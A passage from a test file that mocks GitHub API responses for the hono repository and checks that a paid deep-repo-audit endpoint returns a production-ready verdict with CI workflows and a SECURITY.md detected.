            { tag_name: "v4.7.0", name: "v4.7.0", published_at: "2026-12-20T00:00:00Z", prerelease: false, draft: false, html_url: "https://github.com/honojs/hono/releases/tag/v4.7.0", assets: [], body: "Release" },
            { tag_name: "v4.6.0", name: "v4.6.0", published_at: "2026-12-01T00:00:00Z", prerelease: false, draft: false, html_url: "https://github.com/honojs/hono/releases/tag/v4.6.0", assets: [], body: "Release" },
            { tag_name: "v4.5.0", name: "v4.5.0", published_at: "2026-11-10T00:00:00Z", prerelease: false, draft: false, html_url: "https://github.com/honojs/hono/releases/tag/v4.5.0", assets: [], body: "Release" },
          ]),
          { status: 200 }
        );
      }
      if (u.endsWith("/contents/.github/workflows")) {
        return new Response(JSON.stringify([{ name: "ci.yml", type: "file" }]), { status: 200 });
      }
      if (u.endsWith("/contents")) {
        return new Response(
          JSON.stringify([
            { name: "SECURITY.md", type: "file" },
            { name: "package.json", type: "file", download_url: "https://raw.githubusercontent.com/honojs/hono/main/package.json" },
            { name: "wrangler.jsonc", type: "file" },
          ]),
          { status: 200 }
        );
      }
      if (u.includes("raw.githubusercontent.com")) {
        return new Response(JSON.stringify({ dependencies: {}, devDependencies: { vitest: "^3.0.0" }, scripts: { test: "vitest run" } }), { status: 200 });
      }
      return new Response(JSON.stringify([]), { status: 200 });
    });

    const res = await app.request(
      "http://localhost/api/deep-repo-audit?repo=honojs/hono",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("80000") } },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const json = (await res.json()) as {
      repo: string;
      overallScore: number;
      verdict: string;
      supplyChainAndCi: { hasCiWorkflows: boolean; hasSecurityMd: boolean };
    };
    expect(json.repo).toBe("honojs/hono");
    expect(json.overallScore).toBeGreaterThanOrEqual(75);
    expect(json.verdict).toBe("PRODUCTION_READY");
    expect(json.supplyChainAndCi.hasCiWorkflows).toBe(true);
    expect(json.supplyChainAndCi.hasSecurityMd).toBe(true);
  });
});
